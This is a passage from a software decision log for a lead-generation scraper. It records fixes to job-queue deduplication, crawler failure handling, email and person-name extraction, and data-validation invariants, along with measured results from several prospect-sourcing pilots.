diagnosis could never conclude the search was exhausted. `NO_PUBLIC_CONTACT` was
unreachable for exactly the buyers it exists to describe. This had been masked
during development by deleting those evidence rows before each re-run.

*The daily backup ran roughly every five minutes.* `BACKUP_INTERVAL` was
declared and never read; the date-based dedup key only suppresses a duplicate
while one is still pending. 152 full backup-and-restore cycles had accumulated.

*The queue let a second worker's result overwrite the first's.* `complete()` and
`fail()` rewrote the row without checking ownership, while the heartbeat stops at
shutdown before in-flight jobs finish — so a reclaimed job could be marked
succeeded by the worker that lost it.

*A surname was still a search term in one path.* `_team_card_html` matched the
bare surname as a substring, the same defect corrected in the surfaces module,
which meant "how we work" could yield a stranger's site as a personal contact.

**Rejected:** the report claimed email extraction without a text separator would
fabricate `Saleshello@acme.com` from `<strong>Sales</strong>hello@acme.com`. It
does not — the plausibility check rejects it. Recorded rather than acted on.

**Known and not yet fixed** (each verified, none data-corrupting): the CSV export
holds a database session open across streaming; three producers enqueue
`prospect.evaluate` under different dedup keys and can race the unique
constraint; `_probe` never returns None for a non-2xx response, making the `www.`
fallback unreachable; `_record_success` runs before the transient-status check,
so a 503 resets the failure counter.

## D-041 — A dedup key is an identity, and lives in one place

**Decision.** Job deduplication keys are constructed by `app/jobq/keys.py`, never
spelled inline.

**Why.** Three call sites enqueued `prospect.evaluate` for the same organization
as `prospect.evaluate:{org}`, `…:after-contact:{org}` and `…:after-email:{org}`.
Dedup applied within each producer and never between them, so three stages
finishing near each other produced three concurrent evaluations of the same
people — racing a unique constraint that then had to catch what the keys should
have prevented. The trigger is not part of the identity: "re-evaluate because
contacts changed" and "…because emails changed" are the same work.

The constraint stays as the last boundary rather than the first, and a
transaction-scoped advisory lock closes the remaining select-then-insert window.

## D-042 — Reachable is not established

**Decision.** `_probe` reports what happened; the caller decides whether that
established the domain, through an explicit `_established()` predicate and a
named `ESTABLISHED_STATUSES` set.

**Why.** The fallback condition was `outcome is None`, which happens only when
the request could not be *made*. A 404 is a perfectly successful request that
establishes nothing, and it returned a dict — so the `www.` fallback and the
DNS fallback beneath it were unreachable for the life of the project. A company
serving a default vhost at the apex and its real site on www was marked
unresolved, the job returned success so it never retried, and buyer discovery
skipped that organization permanently.

Two related corrections came out of the same change: a failing www probe used to
erase what the apex had established, so a parked apex plus an unreachable www
was reported as unresolved; and DNS-only acceptance now fires only when nothing
was reached at all, because a parked page is a real finding and must not be
overwritten by an inference from an A record.

## D-043 — A transient status is a failure

**Decision.** 5xx and timeout-shaped statuses are recorded as failures before
the fetch raises.

**Why.** The success was recorded first, so a 503 zeroed `consecutive_failures`,
`consecutive_blocks` and any cooldown. A host in a bad deploy answering 503 to
everything could never reach the failure threshold, so the crawler kept
hammering it — and the first 503 after a cooldown expired wiped the counter that
had produced the cooldown. Politeness that resets on the server's distress is
not politeness.

## D-044 — Invariants run against the database, not only against fixtures

**Decision.** `python -m app.cli validate` runs 22 invariants against a live
database and exits non-zero on anything critical or high, so it can gate a
deploy. Every invariant is itself covered by a test that constructs the exact
bad state it exists to catch.

**Why.** Tests assert what the code does to data the tests invented. The
defects that have actually mattered here were true statements about data we
held: a role mailbox on a person, a country with no provenance, a switchboard in
a person's phone column, a press headline stored as an address. None was a type
error and none failed a unit test.

**The second half is the important half.** A validator that always passes is
worse than none — it is a green light with no sensor behind it — so
`tests/integration/test_validate.py` breaks each rule deliberately and asserts
the violation is reported, with the offending rows named.

## D-045 — A cooldown is a wait, not a death sentence

**Decision.** `FetchError` carries `retry_after`, and a host in cooldown makes a
job retry at that time rather than die.

**Why.** Counting 5xx as failures (D-043) was right and made a second defect
reachable: five transient failures put a host in cooldown, `_reserve` raised
`permanent=True`, and the runner turned that into `JobStatus.DEAD`. A site
answering 503 for ten minutes would have permanently discarded every queued
`domain.verify`, `buyer.discover` and `contact.acquire` job for it. Only a ban,
which has no expiry, is permanent.

**The pattern worth noticing:** the fix for one silent defect created a worse
one, and the tests written alongside it drove only two failures — one short of
the threshold that triggers it.

## D-046 — Deduplication is "queued and not started"

**Decision.** `uq_jobs_dedup_outstanding` covers `pending` only, and a duplicate
raises the queued job's priority rather than being dropped.

**Why.** The index had covered `running` too. Once a job starts it has already
read its inputs, so a request arriving afterwards represents data it cannot have
seen — and suppressing it dropped exactly the follow-ups that matter: contact
acquisition finding a deliverable address mid-evaluation left every buyer at
that organization reported unreachable with the address sitting on disk. Doing
the work twice is cheap; not doing it is invisible.

`ON CONFLICT DO NOTHING` also pinned each organization's evaluation to whichever
priority its first producer used, so a high-ICP company could queue behind
low-value work. The row now keeps the best priority anyone asked for.

## D-047 — Established is a judgement the caller makes

**Decision.** `ESTABLISHED_STATUSES` excludes `verified_unconfirmed`.

**Why.** It is scored 0.5, below `PRIMARY_DOMAIN_MIN_CONFIDENCE`, so it can
never become a primary domain — and treating it as established stopped the www
probe at exactly the outcome that leaves the organization without a usable
domain. The ICP gate then declines a company whose real, corroborated site was
one request away: the same "company lost for good" ending the fallback fix was
written to prevent, reached by another route.

Two more came out of the same area. The www probe's politeness reservation can
roll the transaction back, which would have discarded the apex probe's evidence
and stored document while leaving its verdict to be committed with no provenance
— so the apex is committed before the network is touched again. And restoring
four hand-picked fields after a failed www probe committed a row that was half
one probe and half the other; the committed state is now read back instead.

## D-048 — A test that cannot fail is not a test

**Decision.** Assertions about durability read through an independent session;
the frontend scanner fails loudly when it cannot find the sources; checks the
schema makes unfireable are labelled and assert their guard instead.

**Why.** Three of this round's own tests proved nothing.

The transient-failure tests read politeness state back through the same session
that wrote it — with `expire_on_commit=False`, that reads memory, and removing
the commit under test left all seven green. They now let the surrounding job
roll back and read through `second_db`, which is the property being claimed;
verified by removing the commit and watching them fail.

The frontend agreement scan resolved to a directory that does not exist outside
one container, and `rglob` on a missing directory yields nothing rather than
raising — so both assertions passed vacuously. Its regex also required a type
parameter, missing every untyped `api.post` and therefore the whole write
surface, and truncated at `${`, collapsing `/api/sources/${key}/enabled` to
`/api/sources`. 8 call sites became 12.

Four invariants cannot be made to fire because a unique constraint and three
cascading foreign keys make their bad states unconstructable. Claiming a test
for them was wrong. They now assert that the guard still exists, so removing it
makes them load-bearing and fails a test on the way past.

## D-049 — The ICP score is currently an ATS-participation score

**Decision.** Recorded, not yet fixed: 45 of the 100 ICP points
(`weight_hiring_signal` 25 + `weight_function_fit` 20) are only obtainable from
ATS job postings, so the score measures whether a company runs a public job
board rather than whether it is worth pursuing.

**Why.** Measured on the live corpus. All 35 `qualified` organizations produced
zero accepted prospects. All six accepted prospects came from the three
`active` organizations scoring 23–38, each scoring 0.0 on hiring_signal and 6.0
of 20 on function_fit. Dropbox scores 81.8 and yields nothing; Clearleft scores
38.3 and yields four.

This is not a sourcing problem that a better source fixes — it will actively
suppress any new source whose companies do not publish job postings, which is
precisely the small practitioner-led shape that has produced every prospect the
platform has. It is left unfixed deliberately: changing scoring and adding a
source in the same step would make neither result attributable.

## D-050 — A description is only the company's own if the page is

**Decision.** Recorded, not fixed. `scoring.py` fills `organization.description`
from the three *largest* `RawDocument` rows for that organization, which is
whichever page happens to be biggest — not whichever page belongs to the
company.

**Why.** Second-hop pages are attached to the organization that led to them, so
a founder's personal site and an unrelated third-party site sit under the same
`organization_id` as the company's own homepage. Live result: Thoughtbot's
description is Twitch's, and Clearleft's is Adactio's. The stored provenance
then reads `"the company's own meta description"` — the record asserts as fact
something that is false, which is worse than the empty field it replaced.

Two of 43 organizations are wrong today; seven have foreign hosts attached and
could be. None of the 22 live invariants detect it, because every one of them
checks that a populated field *has* provenance, not that the provenance is
true. Selection must be restricted to documents whose host matches the
organization's primary domain.

## D-051 — An element boundary is a token boundary

**Decision.** Email extraction reads page text with an explicit separator
between elements, rather than relying on downstream validation to reject what
the extractor should never have produced.

**Why.** `selectolax`'s `text(deep=True)` joins descendant text with nothing
between it, so adjacent elements welded into one run and the address regex read
straight across the boundary. Measured live on the DBA benchmark:
`directorroisin@dynamo.ie` (the title above), `roisin@dynamo.iesiobhan` (the
name below), `4533hello@bloom-london.comstay` (a phone number's tail and the
next word). None of those strings appears anywhere on the page — the extractor
manufactured them.

They failed validation later, so nothing invalid shipped, which is exactly why
this went unnoticed for the project's life. It is not sufficient: a source whose
value is per-person emails cannot depend on a downstream filter to clean up
fabricated candidates, and on `brandon-consultants.com` the welding had hidden
`richard.taylor@` entirely — a real named-person address, lost. After the fix
dynamo.ie yields five real addresses instead of ten candidates of which five
were invented.

The no-parse fallback path strips tags to a space for the same reason; deleting
them would recreate the defect on exactly the malformed pages that reach it.

## D-052 — Sitemaps are the cheapest unexploited signal, and not part of this pilot

**Decision.** Recorded as a follow-up, deliberately not built for the DBA pilot.

**Why.** The strongest measured people-surface signal is a per-person URL path,
worth 9.5× on acceptance rate (28.6% vs 3.0%), and a sitemap exposes those paths
for a single request with no crawling. The codebase has no sitemap support at
all and has never fetched one.

It is excluded from this pilot on purpose. The pilot exists to measure whether
an association directory yields accepted prospects; adding a new crawl
capability at the same time would make the result unattributable to either
change. Sitemap support is its own experiment, measured on its own.

## D-053 — A linked domain is not the person's own site

**Decision.** The personal-site strategy may accept an address that does not
name the person only when the domain it sits on carries that person's name.
On a domain merely linked from their page, the local part is the only evidence
there is, and it must match.

**Why.** The first accepted prospect the DBA pilot produced was false.
`knockknock@thehealth.house` was accepted as the email of Gyuri Ruisz,
Managing Director of Trafik Studio. His team page contains no address at all;
it contains a portfolio image linking a client project. The strategy treated
that outbound link as "his own site", and the rule that makes the strategy work
-- an address on a person's own domain is theirs whatever the local part -- then
donated a stranger's mailbox to a real person. The correct address,
`gyuri@trafik.studio`, was sitting in the directory listing the whole time.

**Why not a score threshold.** That was the first attempt and it does not work.
Measured on the live candidates: thehealth.house 0.60, adactio.com 0.60,
clagnut.com 0.60, chrishow.co.uk 0.60, bigclient.com 0.60. The false positive
and three accepted prospects score identically, so every cut-off either admits
the false positive or destroys the prospects. The score ranks which sites to
try; it cannot answer whose site it is. Only a name in the domain can.

**A second defect found on the way.** `name_parts` was built from the person's
name unchanged while `label` was lowercased, so the test was `"Chris" in
"chrishow"` -- always False. The name bonus had never fired in production for
any person. Fixing the guard required fixing that first, which is why
chrishow.co.uk now scores differently from clagnut.com when previously all
candidates were indistinguishable.

Jeremy Keith and Richard Rutter are unaffected: adactio.com and clagnut.com
carry no name, remain candidates, and their addresses were accepted on local
part (`jeremy@`, and Richard on a non-email surface).

## D-054 — The test suite shares a database with everything else

**Decision.** Recorded, not fixed. The full suite must be run as the only thing
touching `pra_test`, and an interrupted run must have its connections cleared
before the next one starts.

**Why.** Twenty-five failures across `test_evidence.py` and `test_resolution.py`
that pass individually turned out to be `psycopg.errors.DeadlockDetected` at
fixture teardown, not logic errors: one connection holds `AccessExclusiveLock`
for a `TRUNCATE` while another waits on `AccessShareLock` for a read, and
neither yields.

The trigger is concurrency on the shared test database. Killing an interrupted
run leaves connections `idle in transaction` holding locks -- six were still on
`pra_test` after several were stopped -- and the next run deadlocks against its
own predecessor. A running worker container makes it likelier by adding a third
party, but it is not the cause.

This matters beyond convenience. The failures look exactly like real logic
regressions: they name plausible invariants, appear only in full runs, and move
between runs. Reading them as flakes teaches you to ignore a red suite; reading
them as regressions makes you revert correct code. The suite should create and
drop its own database per run rather than sharing a long-lived one.

**First diagnosis was wrong.** Stopping the worker cut the failures from 25 to 2
and I recorded that as the cause. It was a correlation: stopping the worker also
took time, during which the stale connections cleared. `pg_stat_activity` showed
what was actually holding the locks.

**A second failure mode, same root.** A later full run printed every test as a
pass, reached 100%, and still exited 1 with no summary line. The container was
not OOM-killed (`State.OOMKilled` false) -- the pytest *process* was, during
teardown after the last test. The tell is the missing summary: a genuine failure
prints `N failed`, whereas a killed run simply stops. Reading the exit code
alone would have reported a passing suite as broken, and reading the dots alone
would have reported a killed suite as clean. Both are needed.

## D-055 — A flushed document does not survive the caller's rollback

**Decision.** The association-directory adapter commits the directory document
before yielding any candidate, rather than relying on the flush inside
`store_fetch_result`.

**Why.** Found by independent review, not by any test. The discovery handler
catches a failure on one candidate, calls `session.rollback()`, and continues to
the next — a deliberate guarantee that "one malformed candidate must not lose
the whole batch". The adapter read `document.id` lazily inside its yield loop.
After a rollback the ORM still returns the UUID, but the row is gone, so every
remaining candidate would carry a `raw_document_id` pointing at a deleted row
and fail its foreign key in turn.

The effect inverts the guarantee it was written to uphold: **one bad member
entry would silently cost every remaining member of the directory**, reported
only as N separate per-candidate errors. It did not fire in the pilot because no
entry happened to be malformed. It was waiting for the first directory that had
one.

## D-056 — A name-matching rule must not assume a name is long, or ASCII, or unpunctuated

**Decision.** `person_email_is_not_a_foreign_role_mailbox` compares every name
token regardless of length, and flattens both the name and the local part to
alphanumerics before comparing.

**Why.** Found by independent review. The check filtered tokens at `len >= 3`,
which erases most Chinese, Korean and Vietnamese names entirely — and an empty
token set fell straight through to a violation, so "Bo Ng" with `bo@` was
reported as a false attribution. Apostrophes were never stripped from the name
while the local part had none, so "Anne O'Brien" could never match `aobrien@`.

The invariant is severity `high`, so each of those would have been a hard
failure on the first corpus containing a short or punctuated name. It stayed
green only because there are five person-linked emails, all of them Western and
long. A data-quality check that reports real people as defects is worse than no
check: it trains the reader to ignore the output.

## D-057 — "Rare" is not "never"

**Decision.** Founder, Editor, Producer, Planner and Architect were removed from
`_NEVER_A_SURNAME`. The list keeps only role nouns with no attested surname use.

**Why.** Found by independent review. The list's own docstring requires every
entry to be "a word no person is plausibly called", and Founder is an attested
English occupational surname of exactly the Baker/Mason/Smith formation the
docstring cites as the reason to be careful. The list contradicted its own
stated criterion.

The stakes are asymmetric in the usual direction but not harmlessly so: an
invariant now enforces this list against the live `people` table, so a real
person named Editor or Founder would not merely be dropped at extraction — they
would become a hard validation failure that could only be cleared by editing
this list. A guard that cannot be satisfied by correct data is a defect.

## D-058 — The address-publishers and the buyers are disjoint populations

**Decision.** Recorded as the finding that ends the contact-acquisition search.
A known buyer whose employer publishes only a shared mailbox cannot be resolved
to a direct contact by any legitimate zero-cost public-web route measured here.

**Why.** Seven person-shaped addresses exist in the corpus with no person
attached, and **not one matches a discovered buyer**. Chefkoch publishes its
press officer's address while all five of its Managing Directors publish
nothing. Icon Creative publishes `stacey@` while its Creative Director and Head
of Marketing publish nothing.

That is not an extraction gap. A shared inbox exists *so that* individuals are
not contacted directly — the company is stating a policy, not withholding a fact
we can recover. Every route that circumvents it either returns nothing or
fabricates: both of the project's false positives (D-053) came from the single
route that ever produced a contact.

Supporting measurements, all live:

- 16 buyers have their employer's own page about them; six read directly, **0
  person emails and 0 person phones** on any of them
- 14 per-person pages exist corpus-wide; **1** links a name-bearing personal
  domain (`chris-how` → `chrishow.co.uk`)
- **2** genuinely person-shaped observed addresses exist in total; **0** domains
  hold the two needed to learn a pattern, so email inference has no input
- **0** person phones from any route, across 109 buyers
- author, byline, speaker, association and public-document routes: **0 each**

The one repeatable route — employer page → the person's own website — is a
property of the person, not a method. Clearleft is the sole company in 93 whose
team pages link its people's own sites, and it produced four of six accepted
prospects.

**Consequence.** Continuing to hunt direct contacts is not the work. The
decision that matters is a product one: whether a named, evidenced
decision-maker reachable through their employer's published mailbox is worth
shipping. If it is not, a ₹0 public-web budget cannot produce this product, and
that should be said plainly rather than absorbed as another failed source.

## D-059 — The metric, not the sources, was the failure

**Decision.** Recorded. Under the new objective — maximum useful human prospect
data per unit of crawl cost — the platform's output is **92 records, not 6**,
and the ranking of every source inverts.

**Why.** Nothing was acquired to discover this. 92 of 109 buyers already hold a
real person, a credible buyer-tier role, a resolved organization, a verified
domain, an ICP score, evidence, and a working contact route. They were reported
as failures because `accepted` required a *person-level* contact, and 87 of them
have a company-level one.

Source ROI recomputed on the same rows:

| Source | useful/request | accepted/request |
|---|---:|---:|
| imprint_pilot_de | **0.596** | 0.0175 |
| greenhouse | 0.317 | 0.0000 |
| operator_list | 0.281 | **0.0877** |
| dba_directory | 0.233 | 0.0000 |

The German statutory imprint pilot was written off as a near-total failure. On
the same data it is the **best source the project has**, by a factor of two,
because a statutory imprint is legally required to name the natural persons
representing the company *and* publish a company contact — which is exactly the
record the new objective wants.

Its failure was never the source. It was the metric.

**What did not change.** No acceptance rule, no attribution rule, no contact
ownership rule. `hello@company.com` is still a company contact and still may not
be written into a person's field. This changes what the platform ships, not what
it believes.

## D-060 — A derived label stored without an invariant drifts

**Decision.** Recorded, not fixed. `prospects.contactability` disagrees with the
fields it is derived from on 4 of 109 records.

**Why.** Three Airbnb buyers are stored `company_only` while Airbnb has neither
a `contact_email` nor a `phone` — the label claims a contact route that does not
exist. It is the same class of error as a description asserting "the company's
own meta description" while holding another company's text (D-050): a derived
value outliving the inputs that justified it.

None of the 26 live invariants detects it, because they check that a populated
field *has* provenance, not that a derived field still *agrees with its
sources*. Any work that makes contactability a headline product metric must ship
with an invariant asserting it recomputes to the stored value.

The fourth disagreement is not a defect: Richard Rutter is `person_contact` on a
non-email personal surface while his employer also publishes a company contact,
and the stored label is the more precise of the two.

## D-061 — A postal address is not a contact route

**Decision.** `COMPANY_ONLY` requires a mailbox or a number.
`organization_address` no longer counts, and an invariant asserts the derived
label still recomputes to its stored value.

**Why.** Three Airbnb buyers were stored `company_only` while Airbnb had neither
a `contact_email` nor a `phone`. The label was justified solely by
`headquarters_address` — which for Airbnb was not an address at all but a stored
press-release headline, "Airbnb announces the Airbnb 2022 Summer Release".

Two errors compounded. An address cannot be sent to, so counting it as a contact
route made `COMPANY_ONLY` mean something weaker than it claims; and the derived
label then outlived the inputs that had justified it, which is the same class as
a description asserting it came from the company's own page while holding
another company's text (D-050). Asana is the honest version of the same shape: a
real postal address and still no way to reach anybody.

The new invariant is load-bearing — removing an organization's email and phone
makes it fire.

## D-062 — A company may quote its own owner

**Decision.** A quote credit is exempt from testimonial suppression when the
element states name and title together, names no other employer, and the title
is ownership-level (owner, founder, co-founder, proprietor, principal).

**Why.** `r-design.co.uk/people/` carries "Dave Richmond: Owner & Creative
Director" in a `<blockquote><footer>`, and he is the founder of the company
whose page it is. Quotation context deleted him outright, because a credit
normally names somebody at *another* company.

The exemption is deliberately narrow. A quoted customer is credited with their
own ordinary job — "VP Marketing", "Head of Marketing", and routinely "Chief
Executive Officer" — so tier alone is not enough; only ownership words qualify.
Measured across all 42 zero-buyer qualified organizations, it recovers exactly
**one** buyer. It is recorded as a one-organization fix rather than a
breakthrough, and it does not weaken the general guard: quoted VPs, CEOs and
CTOs are all still rejected.

**A defect the exemption exposed.** `names_a_different_employer` was being
consulted on the *normalised* title, and `normalize_title` strips a trailing
employer — "Founder, Globex Industries" becomes "Founder". That was harmless
while every quoted candidate was deleted and stopped being harmless the moment
one was kept. The exemption now judges the raw title.

## D-063 — Page furniture is rejected by context, not by a blacklist

**Decision.** Three classes of fabricated buyer are rejected structurally: a
bolded element followed by a colon is a field label, a portfolio credit is a
client, and a title that reads as prose is not a title.

**Why.** All three passed `looks_like_person_name` — they are correctly-shaped
capitalised strings — so nothing about the name itself could catch them.

* **"VAT ID No"**, stored as a Managing Director at Getsafe. Its imprint is a
  run of `<strong>Label</strong>: value` pairs and the real directors sit in
  plain text, so proximity walked past them to the next bold element. The signal
  is the punctuation that follows, not the words: a label is followed by a
  colon. Structural, so it holds for labels nobody has seen yet.
* **"Campina Ingredients"**, stored as a buyer at Osborne Pike with the title
  "Biotis See more work A true partner who". It is a client in a portfolio
  overlay, and the comma split it into a plausible name and eleven words of
  marketing copy.
* **Marius Blaesing**, a real person whose title read "CTO and co-founder of
  Getsafe See news Open PDF".

The last two share a cause: one buyer word anywhere in a long run classifies the
whole run. Captured titles are now trimmed at the sentence boundary and capped
at six words — measured, every real title in the corpus is four or fewer, and
both fabrications are eight and nine.

The cap was initially applied without the trim and **broke an existing test**:
"Chief Technology Officer. The office is in New York" is a genuine title with a
sentence stuck to it. Trimming first keeps it.

## D-064 — The company's own structured data, read for nothing

**Decision.** `Organization` and `LocalBusiness` JSON-LD is parsed from
already-stored, company-owned pages. Zero network requests.

**Why.** Measured: 45 of 93 organizations carry a company node, and none of it
had ever been read. It is the company describing itself in machine-readable
form, so it is `observed` rather than inferred, and nothing has to be guessed
out of prose -- which matters because guessing out of prose is exactly what was
measured and rejected before (D-038).

Live gain across the corpus, at no request cost:

| Field | Before | After |
|---|---:|---:|
| founded_year | 0 | 15 |
| headquarters_address | 23 | 40 |
| contact_email | 46 | 49 |
| phone | 42 | 46 |
| employee_count | 0 | 3 |
| industry | 0 | 3 |

**Three refusals are the point of the module.**

*Headcount* is read only from `numberOfEmployees`, only when it is a plain
number, and never from text. "50-200", "over 300" and "several hundred" all
leave the field unknown, because picking an end of a range invents precision the
source did not state.

*Industry* is read only from a closed vocabulary of schema.org business
subtypes. Two live cases forced this: Map Project Office types its node
`["Person", "Organization"]`, and taking the first non-generic entry stored an
industry of **"Person"**; and a generic `Organization` means "a company", which
is not an industry. Measured consequence: **no company in the corpus uses a
business subtype**, so industry from JSON-LD yields 3 of 93 and the honest
answer is that this field is mostly unavailable from this source.

*`sameAs`* is company-level and cannot become a person's professional URL.
273 links across 28 organizations are almost entirely company profiles --
Instagram 44, LinkedIn 43, Facebook 34 -- and `CompanyFacts` has no person-level
field at all, so there is nowhere for one to be written by accident.

Address quality is visibly better than the existing free-text path: all 17
JSON-LD addresses are well-formed, while several of the 23 pre-existing ones
absorbed neighbouring text ("Waldhofer Str. 10269123 Heidelberg: +49 6221…").
Those are older and unrelated, and are left alone.

## D-065 — A trade association's membership is not an ICP

**Decision.** The BVDW pilot fails all three kill criteria and BVDW will not be
scaled. The thresholds are unchanged from `SMB_PROSPECT_STRATEGY.md`.

**Why.** Measured: 50 organizations, 42 qualified, 46 buyers, **10 of them
false**. After removing the false ones, 33 useful prospects from 138 requests =
**0.239 per request**, against 0.627 for the original 20-company German imprint
pilot on the same country, the same statute and the same pipeline.

The statute did not stop working. **The company selection got worse.** The
original 20 were hand-picked SMB agencies and product companies; a trade body's
full membership mixes those with adtech platforms, media groups and large
corporates — Verve, Impact, Valtech, Mediaplus — which publish executive teams
without imprints naming reachable individuals. Buyers per qualified organization
fell from 2.11 to 0.86, and every wrong-employer attribution came from that
larger-company tail.

**On the 0.30 threshold.** Counting every buyer produced, useful/request is
0.304 — clearing the kill line by one buyer. Counting only buyers that survive
attribution review, it is 0.239. The second number is the real one: a false
record is not a prospect needing improvement, it is not a prospect, and the
0.004 margin sits entirely inside the error the false attributions create.

## D-066 — English extraction guards do not transfer to German

**Decision.** Recorded, not yet fixed. Seven of the ten false attributions are
German page furniture stored as people, and every one passes
`looks_like_person_name`.

**Why.** In German every noun is capitalised, so "Sitz der Gesellschaft"
(registered office), "Externe Links" (external links) and
"Omnichannel Zielgruppenansprache" (a marketing slogan) are structurally
identical to "Andreas Lang". The existing guards are English vocabularies —
`_NEVER_A_SURNAME` holds English role nouns, `_ROLE_LEADING_WORDS` English title
words — and none contains *Geschäftsführer*, *Sitz* or *Externe*.

The fix must be contextual rather than a German word list, for the same reason
"VAT ID No" was fixed structurally (D-063): a list only ever catches the
examples already seen, and this corpus has just demonstrated that a new language
produces a new set.

**Consequence for strategy.** No German-language source should be scaled until
this is closed. The BVDW cohort is already acquired and on disk, so re-measuring
after the fix costs zero new requests.

## D-067 — An employer named with a preposition is still an employer

**Decision.** Recorded, not yet fixed. `names_a_different_employer` inspects
only a comma-separated trailing segment, so "Chief Operating Officer, Globex" is
caught while **"CEO of Aligent"** and **"Director of Global Partnerships At
Viant"** are not.

**Why.** Three people were stored at the wrong company, and two of the three
carried their real employer *in their own title*. This is the more dangerous of
the two false-attribution classes: a fabricated name like "Externe Links" is
obviously wrong to anyone reading the export, whereas "Alex Johnson, CEO,
Framen" looks entirely correct and is not.

## D-068 — The own-owner exemption needed a whole-title test, not a comma

**Decision.** A quoted credit is exempt from testimonial suppression only when
the title is *entirely* an ownership phrase. Found by independent review.

**Why.** The first version rejected only titles containing a comma, and
`_split_name_and_title` accepts six separators. Verified: "Jane Client - Founder
of Globex Industries", "Robert Buyer | Owner Northwind Traders" and even the
comma form were all kept as prospects at the quoting company — the exact
wrong-employer record the quotation rule exists to prevent, **newly introduced
by my own fix** (D-062).

The docstring's safety argument was also false. It claimed the caller's employer
check covered this; `names_a_different_employer("Founder of Globex Industries",
"Acme Design")` returns `None`, because it matches comma and "at" forms, not
"of X". The comma test was redundant with the caller rather than compensating
for it, so the exemption had no independent guard at all.

## D-069 — A label rule that cannot tell a label from a name is a recall bug

**Decision.** `_is_a_field_label` defers on anything that reads as a person's
name. Found by independent review.

**Why.** The rule was purely structural — "is the next text a colon" — which is
exactly the shape of the ordinary `<strong>Jane Smith</strong>: Chief Executive
Officer` team card. Verified: zero people extracted from that layout, at all
three name-search paths, so there was no fallback. It was a silent recall
regression across a common layout, introduced to catch one string.

"VAT ID No" reads as a name and so is now exempt from *this* rule — and is still
rejected, one layer on, by the prose-title cap. Two narrow guards cooperating
beats one broad guard that cannot distinguish the cases.

Measured effect on the corpus: organizations yielding people **32 → 40**,
distinct people **117 → 163**. Those were being dropped.

## D-070 — Reading a structured field does not make the number a headcount

**Decision.** `numberOfEmployees` is rejected when a declared unit is not
people, when only `minValue` is present, and when the digits are non-ASCII.
Found by independent review.

**Why.** The module docstring promised the structured field made D-038
impossible. It does not. Verified: `{"value": 300000, "unitText": "customers"}`
was read as 300,000 employees — the customer-count failure the text extractor
was rejected for, reproduced through the field called safe. `minValue` was
taking the bottom of a range while the sibling comment forbids exactly that for
the string form. And `str.isdigit()` is Unicode-aware, so "٣٠٠" parsed to 300.

## D-071 — Parse HTML with the HTML parser

**Decision.** JSON-LD blocks are found with `selectolax`, not a regex, and the
walk is depth- and count-bounded. Found by independent review.

**Why.** `<script[^>]*type=…>(.*?)</script>` with `DOTALL` is quadratic: every
unterminated `<script` open restarts a whole-document scan. Measured 2.6s at
4,000 opens and **47s at 16,000** — against a 5 MB response cap, roughly an hour
of CPU on one page, synchronously on the scoring worker. After the change,
16,000 opens takes **0.00s**.

Switching also fixed a coverage gap for free: the recursive walk finds
`{"@type": "WebPage", "publisher": {"@type": "Organization"}}`, one of the
commonest real shapes, which the top-level-plus-`@graph` reader missed entirely.

## D-072 — Three smaller review findings

**An early `break` cost contact fields.** Enrichment stopped scanning documents
after the first that yielded *anything*, so a homepage supplying a description
ended the scan before the contact page's phone and email were read. Since
contactability now rests solely on those two fields, that break was the
difference between `COMPANY_ONLY` and `NONE`.

**A substring type test admitted role wrappers.** `OrganizationRole` is
schema.org's *role* object: its `name` is a job title and its `telephone` is
role-scoped, and both were being written onto the organization. Now an exact
match on the final path segment.

**An abbreviation is not a sentence.** `(?<=[a-z])\.\s+[A-Z]` fired on "Sr.",
"Dr.", "Jr." and "Prof.", trimming "Sr. Director of Engineering" to "Sr", which
then failed the buyer classifier and dropped the person entirely — concentrated
in exactly the German and Austrian imprints this work targets. The boundary now
needs a four-letter word before the period, in a lookbehind so the word itself
survives.

## D-073 — The reaper must free what it can, not fail whole

**Decision.** Expired leases are reclaimed one job at a time, each in its own
savepoint. A job whose `dedup_key` is already held by another outstanding job is
retired as `dead` rather than retried.

**Why.** Found by checking a background task I had already reported as
"actively working" — it was, an hour earlier, and had since stopped.

Two `contact.acquire` jobs shared a `dedup_key`: a re-queue while the first was
still in flight. `uq_jobs_dedup_outstanding` covers `pending` only (D-046), so
reclaiming both in one bulk `UPDATE ... WHERE id IN (...)` violated it, the whole
transaction rolled back, and **no** job was freed. The worker logged
`UniqueViolation` every forty seconds for over an hour, and every other expired
lease queued up behind it.

The failure is the shape that matters: **the mechanism that exists to make the
queue survive a dead worker was itself unable to make progress**, and it failed
silently — the container stayed `healthy`, the job stayed `running`, and nothing
surfaced except a warning in a log nobody was reading. A bulk statement is
atomic, which is usually the point; here it meant one bad row poisoned the batch.

Retiring the duplicate rather than retrying it is deliberate: the other job
carrying that key is already back in the queue and will do the work, so a retry
would either collide again or duplicate effort.

Verified live — the two stuck jobs cleared to one `pending` and one `dead`
immediately on restart, and mutation-tested: restoring the bulk update
reproduces the `IntegrityError`.

## D-074 — "of" names an employer or a function, and only the tail can tell

**Decision.** `names_a_different_employer` now recognises prepositional
employers — "of X", "at X", "bei X", "von X" — gated on a closed vocabulary of
business functions.

**Why.** The rule understood only comma-separated employers, so three people
were stored at the wrong company and two of them carried their real employer in
their own title: "CEO of Aligent", "Director of Global Partnerships At Viant".

"of" had been deliberately excluded, and the original comment gives the reason:
"Head of Sales" and "VP of Engineering" name a function, not a company. That
reasoning was right, and the conclusion was too broad. Measured on every live
title containing a preposition:

```
Head of Marketing / Director of Technology     -> a function
CTO and co-founder of Getsafe                  -> a company
Founder & owner of Seidenfadenknits            -> a company
```

**The preposition does not separate them; what follows it does.** A closed
function vocabulary means an unrecognised word leaves the title alone rather
than guessing — the failure direction here deletes a real buyer, so the rule
fails toward keeping one.

Applied to the live corpus it flags exactly two stored buyers, and both are
genuine defects the old rule missed: Mark Hodge ("VP of Marketing McCain") at
BrandOpus, and Barbara Seidenfaden ("Founder & owner of Seidenfadenknits") at
Jimdo.

## D-075 — German page furniture is rejected by grammar, not by a word list

**Decision.** `reads_as_prose` rejects a candidate whose text reads as a
sentence fragment, a label, or a commercial-partner phrase.

**Why.** Seven false buyers in the BVDW pilot were German page furniture, and
every one passed `looks_like_person_name`. **In German every noun is
capitalised**, so "Sitz der Gesellschaft" and "Externe Links" are structurally
identical to "Andreas Lang". A word list cannot close that — the next page
produces a noun nobody has listed — so the rules are grammatical:

* a leading function word marks a fragment: no job is called "dem Chief Digital
  Officer" or "der Studio Gong";
* a function word *inside* a short phrase marks prose, unless the phrase opens
  with a real role — "Chief Growth Officer & Mitglied der Geschäftsleitung" is a
  genuine title and contains "der";
* "Partner" without seniority or ownership is a commercial relationship: "AWS
  Partner" and "Stripe Partner ecosystem" are not people.

